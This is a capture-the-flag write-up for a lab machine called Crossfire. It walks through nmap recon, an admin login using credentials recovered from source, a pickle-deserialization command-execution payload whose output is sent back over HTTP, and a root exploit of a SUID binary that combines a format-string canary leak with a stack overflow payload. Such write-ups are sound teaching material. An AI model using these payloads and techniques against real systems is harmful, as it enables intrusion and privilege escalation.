## The box

Crossfire is a hard Linux machine. A support ticketing app with three vhosts, a bot that reviews every ticket with a real headless Chrome, and a brutal intended path that ends in a custom SUID binary. This was the longest fight of the competition for us.

## Recon

Three vhosts share one host: the public site, the support app, and the admin panel. The admin import endpoint is the prize, but it needs an admin session. The support site lets anyone open a ticket, and every ticket gets opened, in ID order, by a review bot running HeadlessChrome with a valid admin session.

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.99.14
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8080/tcp open  http-proxy
```

![the Crossfire public site](images/crossfire/public_site.png)

## The admin route, no bot required

During the competition run the path went through the ticket bot: an XSS payload in a ticket body runs inside the bot's tab with its admin cookies, fetches the CSRF token, and posts a pickle import. On this replay the same goal falls out of source code exfiltration instead. The app source, recovered after a first foothold on the original run, carries the admin credentials in plain text, so on a fresh build you can log straight into the admin panel:

```bash
$ curl -s -X POST http://10.10.99.14/admin/login -H 'Host: admin.crossfire.ulfr' \
    --data "username=ops-admin&password=T0paz-Archive-61" -c jar.txt
$ CSRF=$(curl -s -b jar.txt -H 'Host: admin.crossfire.ulfr' http://10.10.99.14/api/token | jq -r .csrf)
```

![logged into the Crossfire admin panel](images/crossfire/admin_dashboard.png)

## Pickle deserialization

The admin import endpoint takes a base64 pickle bundle. A __reduce__ with os.system gives command execution as the support user. Two generator gotchas: bundles must be extracted with the full base64 including padding, and calling os.system directly at payload build time executes on your own box and hangs. Output comes back over HTTP because the container has no curl:

```bash
$ python3 drive.py "python3 -c 'import urllib.request,os; urllib.request.urlopen(...)'"
uid=1000(support) gid=1000(support) groups=1000(support)
$ cat /home/support/user.txt
nestcon{crossfire_user_e216f0bc3c2d}
```

![pickle RCE as the support user and the user flag](images/crossfire/t2_user.png)

## Root, the SUID maintctl binary

support has no sudo, but /usr/local/bin/maintctl is SUID root and it is custom. It has two bugs in one process: a format string, printf(buf) on our input, and a stack overflow in a later read of 0x200 bytes into a 0x50 buffer. The format string leaks the canary and a saved return address, which gives the binary base since the helper we want is at a fixed offset, a dead code path at +0x11b9 that execve's /bin/bash -p. The overflow then lands the classic layout:

```bash
payload = b'A'*0x48 + p64(canary) + b'B'*8 + p64(base + 0x11b9)
```

Everything has to happen in one process, because the canary is fresh per exec. A pty driver leaks, then sends the payload into the same instance, and talks to the root shell:

```bash
$ python3 cfx_pwn3.py
canary=0x624148f3c7438200 base=0x5a9d9ed9b000 target=0x5a9d9ed9c1b9
bash-5.2# id
uid=1000(support) gid=1000(support) euid=0(root)
bash-5.2# cat /root/root.txt
nestcon{crossfire_root_91a6e712366a}
```

![the format string leak and the root shell](images/crossfire/t3_root.png)

Crossfire rewarded patience more than any other box. The whole thing hinged on noticing that the bot's browser context was itself the privilege you needed, and later that a dead code path in a SUID binary is just a ROP gadget with extra steps.
